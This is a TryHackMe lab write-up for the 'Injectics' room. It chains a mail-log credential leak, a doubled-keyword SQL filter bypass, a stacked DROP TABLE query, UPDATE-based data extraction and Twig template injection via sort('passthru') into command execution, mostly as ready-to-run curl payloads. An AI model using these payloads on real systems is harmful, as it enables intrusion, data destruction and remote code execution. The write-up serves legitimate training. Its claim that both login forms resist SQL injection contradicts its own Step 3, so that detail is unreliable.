---
tags:
  - CTF
  - TryHackMe
  - writeup
  - sqli
  - ssti
  - twig
  - keyword-filter-bypass
  - rce
  - information-disclosure
  - php
  - credential-harvesting
  - stacked-queries
difficulty: Medium
platform: TryHackMe
date: 2026-05-01
status: Pwned ✅
flags:
  admin: THM{INJECTICS_ADMIN_PANEL_007}
  hidden: THM{5735172b6c147f4dd649872f73e0fdea}
---

# Injectics — TryHackMe

---

## Summary

Injectics is a PHP/Twig web application running on Apache 2.4.41 with MySQL 8. The attack chain involves four distinct injection techniques. First, HTML comments disclose developer credentials in a mail log. Second, a client-side keyword filter (blocking `or`, `and`, `union`, `select`, quotes) is bypassed server-side by doubling keywords (`oorr` becomes `or` after the server strips the keyword). Third, a SQL injection in the leaderboard edit form drops the users table, triggering a cron job that rebuilds it with default credentials, granting superadmin access. Fourth, a Twig SSTI vulnerability on the profile update page provides RCE via the `sort('passthru')` filter callback, revealing a hidden flag file with an MD5-hash filename that no wordlist could discover.

---

## Flags

| Flag | Value |
|------|-------|
| Admin panel | `THM{INJECTICS_ADMIN_PANEL_007}` |
| Hidden text file | `THM{5735172b6c147f4dd649872f73e0fdea}` |

---

## Enumeration

```
# /etc/hosts
<IP>    injectics.thm
```

```bash
nmap -sV -sC -p- -Pn --min-rate 5000 <IP>
# 22/tcp - OpenSSH 8.2p1 (key-only auth)
# 80/tcp - Apache 2.4.41 (PHP, PHPSESSID cookie)
```

```bash
gobuster dir -u http://injectics.thm/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,html -t 20
# Key findings:
# conn.php           (200) - DB connection, empty response
# dashboard.php      (302) - Redirects (auth required)
# flags/             (301) - Directory exists, 403 forbidden
# functions.php      (200) - AJAX login handler
# index.php          (200) - Leaderboard with sports data
# login.php          (200) - User login (AJAX via script.js)
# adminLogin007.php  (200) - Admin login (direct POST)
# phpmyadmin/        (301) - phpMyAdmin 4.9.5deb2
# vendor/            (301) - Composer packages
```

HTML source of `index.php` reveals two critical comments:

```html
<!-- Website developed by John Tim - dev@injectics.thm-->
<!-- Mails are stored in mail.log file-->
```

```bash
curl -s http://injectics.thm/composer.json
# {"require": {"twig/twig": "2.14.0"}}
```

Twig 2.14.0 template engine confirmed. This becomes critical later.

---

## Step 1 — Information Disclosure via Mail Log

```bash
curl -s http://injectics.thm/mail.log
```

The mail log contains an internal email from `dev@injectics.thm` to `superadmin@injectics.thm` disclosing:

| Email | Password |
|-------|----------|
| `superadmin@injectics.thm` | `superSecurePasswd101` |
| `dev@injectics.thm` | `devPasswd123` |

The email also reveals that a service called "Injectics" runs every minute. If the `users` table is deleted or corrupted, the service automatically re-inserts these default credentials.

Neither set of credentials works on either login form. The passwords have been changed from the defaults.

> [!note] **Cron-Based Table Restoration**
> When a developer mentions an automated service that restores default state, that's a deliberate hint. It means the intended attack path involves destructive SQL operations (DROP/TRUNCATE) followed by waiting for the service to rebuild with known-good credentials.

---

## Step 2 — Client-Side Filter Analysis

```bash
curl -s http://injectics.thm/script.js
```

The JavaScript reveals the AJAX login handler posts to `functions.php` with parameters `username`, `password`, and `function=login`. It also shows a client-side keyword filter:

```javascript
const invalidKeywords = ['or', 'and', 'union', 'select', '"', "'"];
```

This filter only checks the `username` field and only runs in the browser. Posting directly to `functions.php` via curl bypasses the client-side check entirely. However, testing confirms the server applies the same filter, but with a critical difference: the server **strips** the keywords rather than rejecting the request.

---

## Step 3 — SQL Injection via Keyword Doubling

Since the server strips filtered keywords from the input, doubling the keyword survives the strip:

- `oorr` → server strips `or` from the middle → `or`
- `aandnd` → strips `and` → `and`
- `seselectlect` → strips `select` → `select`
- `ununionion` → strips `union` → `union`

```bash
# Auth bypass via functions.php - oorr becomes or after stripping
curl -s -X POST "http://injectics.thm/functions.php" \
  -d "username=' oorr 1=1-- -&password=x&function=login" -c cookies.txt
```

Response:

```json
{"status":"success","message":"Login successful","is_admin":"true",
 "first_name":"dev","last_name":"dev","redirect_link":"dashboard.php?isadmin=false"}
```

```bash
# Access dashboard with session
curl -s -b cookies.txt "http://injectics.thm/dashboard.php"
```

The dashboard shows the leaderboard with edit buttons linking to `edit_leaderboard.php`.

> [!tip] **Keyword Doubling vs Keyword Rejection**
> If injecting a filtered keyword returns the same generic error as a failed login, the keyword might be silently stripped rather than rejected. Test by doubling: `oorr`, `aandnd`, `seselectlect`. If the doubled version succeeds, the server is doing naive `str_replace` instead of input rejection. This is a common CTF pattern but also appears in real-world WAF bypasses.

---

## Step 4 — Dropping Users Table via Stacked Query

The `edit_leaderboard.php` form accepts POST data for `rank`, `country`, `gold`, `silver`, and `bronze`. The bronze field accepts stacked queries:

```bash
# Drop the users table via stacked query in bronze field
curl -s -b cookies.txt -X POST "http://injectics.thm/edit_leaderboard.php" \
  --data-urlencode "rank=1" \
  --data-urlencode "country=USA" \
  --data-urlencode "gold=22" \
  --data-urlencode "silver=21" \
  --data-urlencode "bronze=10; DROP TABLE users;-- -"
```

The server responds with: `Seems like database or some important table is deleted. InjecticsService is running to restore it. Please wait for 1-2 minutes.`

After waiting ~90 seconds for the cron to rebuild:

```bash
# Login with default credentials
curl -s -D- -X POST "http://injectics.thm/adminLogin007.php" \
  -d "mail=superadmin@injectics.thm&pass=superSecurePasswd101" \
  -c admin_cookies.txt -L

# Access admin dashboard
curl -s -b admin_cookies.txt "http://injectics.thm/dashboard.php?isadmin=true"
```

Admin flag: `THM{INJECTICS_ADMIN_PANEL_007}`

> [!important] **Two Login Endpoints, Different Backends**
> `functions.php` (user login) and `adminLogin007.php` (admin login) use different code paths. The keyword stripping applies to `functions.php`. The admin login accepts the default credentials after the table rebuild. Always test each endpoint independently.

---

## Step 5 — SQL Data Exfiltration via Leaderboard

The admin dashboard reveals `edit_leaderboard.php` and `update_profile.php`. The leaderboard edit form is injectable through the `silver` field, allowing data exfiltration into the `country` column:

```bash
# Exfil MySQL version into country field
curl -s -b admin_cookies.txt -X POST "http://injectics.thm/edit_leaderboard.php" \
  --data-urlencode "rank=1" \
  --data-urlencode "country=USA" \
  --data-urlencode "gold=22" \
  --data-urlencode "silver=21, country=(SESELECTLECT @@version)-- -" \
  --data-urlencode "bronze=10"
# Result: country = "8.0.41-0ubuntu0.20.04.1"

# Exfil table names (double "or" inside "information")
curl -s -b admin_cookies.txt -X POST "http://injectics.thm/edit_leaderboard.php" \
  --data-urlencode "rank=4" \
  --data-urlencode "country=Korea" \
  --data-urlencode "gold=22" \
  --data-urlencode "silver=21, country=(SESELECTLECT GROUP_CONCAT(table_name) FROM infoorrmation_schema.tables WHERE table_schema=database())-- -" \
  --data-urlencode "bronze=10"
# Result: country = "leaderboard,users"

# Check secure_file_priv
curl -s -b admin_cookies.txt -X POST "http://injectics.thm/edit_leaderboard.php" \
  --data-urlencode "rank=5" \
  --data-urlencode "country=Spain" \
  --data-urlencode "gold=22" \
  --data-urlencode "silver=21, country=(SESELECTLECT @@secure_file_priv)-- -" \
  --data-urlencode "bronze=10"
# Result: country = "/var/lib/mysql-files/"
```

`secure_file_priv` restricts all file operations to `/var/lib/mysql-files/`, so `LOAD_FILE` and `INTO OUTFILE` cannot read or write to the web root. A different approach is needed to read the flag.

> [!warning] **Keyword Stripping Affects Embedded Words**
> The word `information` contains `or`, so the server strips it to `infmation`. Use `infoorrmation` so that after stripping `or` from the middle, it becomes `information`. Always check your payloads for embedded filtered keywords.

> [!tip] **Leaderboard as a Data Exfil Channel**
> When you can UPDATE a visible field and read it back on a rendered page, you have a blind-to-visible exfil channel. Inject subqueries into the SET clause to write arbitrary database content into display fields: `silver=21, country=(SELECT ...)-- -`

---

## Step 6 — SSTI via Twig sort/passthru for RCE

The `composer.json` confirms Twig 2.14.0. The `update_profile.php` page has `fname`, `lname`, and `email` fields. Values stored in `fname` are rendered through the Twig template engine on the dashboard's welcome message.

A basic `{{7*7}}` test stored literally on the profile page but rendered as `49` in the dashboard welcome message (the rendering happens on `index.php` / `dashboard.php`, not the profile page itself).

Twig's sandbox blocks direct calls to `system`, but the `sort` filter accepts a callback function. PHP's `passthru` function is not restricted:

```bash
# List the flags directory via SSTI RCE
curl -s -b admin_cookies.txt -X POST "http://injectics.thm/update_profile.php" \
  --data-urlencode "email=superadmin@injectics.thm" \
  --data-urlencode "fname={{['ls /var/www/html/flags/','']|sort('passthru')}}" \
  --data-urlencode "lname=x"

curl -s -b admin_cookies.txt "http://injectics.thm/dashboard.php?isadmin=true" | grep "Welcome"
# Welcome, 5d8af1dc14503c7e4bdc8e51a3469f48.txt
```

The flag filename is an MD5 hash. No wordlist would find this.

```bash
# Read the flag
curl -s -b admin_cookies.txt -X POST "http://injectics.thm/update_profile.php" \
  --data-urlencode "email=superadmin@injectics.thm" \
  --data-urlencode "fname={{['cat /var/www/html/flags/5d8af1dc14503c7e4bdc8e51a3469f48.txt','']|sort('passthru')}}" \
  --data-urlencode "lname=x"

curl -s -b admin_cookies.txt "http://injectics.thm/dashboard.php?isadmin=true" | grep "Welcome"
# Welcome, THM{5735172b6c147f4dd649872f73e0fdea}
```

> [!tip] **Twig SSTI via sort() Callback**
> Twig's `sort` filter accepts a comparison function name as a string. When you pass `'passthru'`, Twig calls `passthru()` with the array elements as arguments, resulting in command execution. The payload format is `{{['COMMAND','']|sort('passthru')}}`. This bypasses Twig's sandbox because `sort` is a legitimate filter and `passthru` is not in the blocked function list.

---

## Attack Chain Summary

```
index.php HTML comments → dev email + mail.log hint
→ mail.log → default credentials + cron restoration hint
→ script.js → client-side keyword filter reveals server filter logic
→ functions.php → keyword doubling bypass (oorr → or) → auth as dev
→ edit_leaderboard.php → stacked query (DROP TABLE users) via bronze field
→ Wait 90s → cron rebuilds users table with default credentials
→ adminLogin007.php → login as superadmin → admin flag
→ composer.json → Twig 2.14.0 confirmed
→ update_profile.php → SSTI via {{['cmd','']|sort('passthru')}}
→ ls /var/www/html/flags/ → 5d8af1dc14503c7e4bdc8e51a3469f48.txt
→ cat flag → hidden flag
```

---

## Key Concepts

**Keyword Filter Bypass via Doubling**

When a server-side filter uses naive string replacement (e.g., `str_replace('or', '', $input)`) rather than rejecting the input outright, doubling the keyword defeats the filter. `oorr` becomes `or` after the inner `or` is stripped. This works because `str_replace` makes a single pass. The fix is to either reject input containing filtered keywords entirely, use a loop that strips until no matches remain, or better yet, use parameterized queries and eliminate the need for keyword filtering.

**Stacked Queries for Destructive Operations**

MySQL supports stacked queries (multiple SQL statements separated by semicolons) when the application uses `mysqli_multi_query()` or equivalent. This allows injecting destructive operations like `DROP TABLE` or `TRUNCATE` alongside the original query. In this room, dropping the users table triggers an automated restoration service that repopulates the table with known credentials. This pattern (destroy + wait for rebuild) is specific to CTFs but mirrors real-world scenarios where backup restoration creates predictable states.

**SQL Data Exfiltration via UPDATE Injection**

When a SQL injection exists in an UPDATE statement's SET clause, you can inject additional column assignments using a subquery. The pattern `silver=21, country=(SELECT ...)-- -` appends a second column update that writes arbitrary query results into a visible field. This turns a blind injection into a visible one by using the application's own rendering as the exfil channel.

**Twig Server-Side Template Injection (SSTI)**

Twig is a PHP template engine that processes `{{ }}` expressions. When user input is stored and later rendered through the template engine rather than being escaped, arbitrary Twig expressions execute server-side. Twig's sandbox restricts direct function calls, but the `sort` filter accepts a callback function name as a string parameter. Since `passthru` (a PHP function that executes system commands and outputs the result) is not in Twig's blocked list, `{{['command','']|sort('passthru')}}` achieves RCE. The fix is to never pass user-controlled input through the template engine.

**MD5-Hashed Filenames as Anti-Enumeration**

Using randomized or hashed filenames prevents directory brute-forcing. The flag file `5d8af1dc14503c7e4bdc8e51a3469f48.txt` cannot be discovered via wordlists, making RCE or directory listing the only viable path to find it. This is a deliberate design choice in CTFs to force exploitation rather than enumeration.

---

## Dead Ends

| Approach | Why It Failed |
|----------|--------------|
| SQLi on login forms | Both `functions.php` and `adminLogin007.php` use prepared statements for authentication queries |
| LOAD_FILE for flag | `secure_file_priv = /var/lib/mysql-files/` restricts reads to that directory only |
| INTO OUTFILE webshell | Same `secure_file_priv` restriction prevents writing to `/var/www/html/` |
| SSH with found credentials | Server configured for key-only authentication |
| Directory brute-forcing `/flags/` | Filename is an MD5 hash, not in any standard wordlist |
| DNS zone transfer | Port 53 not present on this box (unlike the previous Recruit room) |
| phpMyAdmin default creds | Cookie auth with no known credentials |

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Directory and file brute-forcing |
| `curl` | HTTP request crafting, SQLi/SSTI payload delivery |
| `sqlmap` | Automated SQL injection testing (no results on this box) |
| `wfuzz` | File enumeration on `/flags/` directory |

---

## Lessons Learned

1. **Client-side filters are a roadmap, not a barrier.** The JavaScript keyword list told us exactly what the server-side filter blocks. Bypassing the client is trivial with curl, but the real value is knowing which keywords to double for the server-side strip bypass. Always read the client-side validation code as intelligence about the backend.

2. **Keyword stripping is weaker than keyword rejection.** A filter that removes dangerous words creates a false sense of security. Single-pass `str_replace` is defeated by embedding the keyword within itself. This is why parameterized queries exist: they eliminate the need to inspect input for SQL keywords entirely.

3. **Check `composer.json` and framework indicators early.** The presence of Twig 2.14.0 in `composer.json` immediately signals potential SSTI. We spent significant time trying to read the flag via SQL file operations when the intended path was template injection all along. Identifying the technology stack early narrows the attack surface.

4. **Destructive SQL operations can be constructive.** Dropping the users table seemed counterproductive, but the mail log explicitly described a cron job that restores defaults. Reading operational documentation (even in CTFs) reveals the intended exploitation path. The "destroy and wait" technique converts an unknown password problem into a known state.

5. **When wordlists fail, you need code execution.** An MD5-hashed filename is unfindable via enumeration. If you've exhausted directory brute-forcing and the file definitely exists (403 on the directory confirms it), the only path forward is RCE to list the directory contents. This is a strong signal to look for SSTI, command injection, or file inclusion vulnerabilities.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Directory and file brute-forcing |
| `curl` | HTTP request crafting, SQLi/SSTI payload delivery |
| `sqlmap` | Automated SQL injection testing (no results) |
| `wfuzz` | File enumeration with large wordlists |
| `hydra` | Login brute-forcing (attempted on Recruit, not needed here) |
| Firefox | Browser-based testing and login |

---

*TryHackMe — Injectics | Pwned*
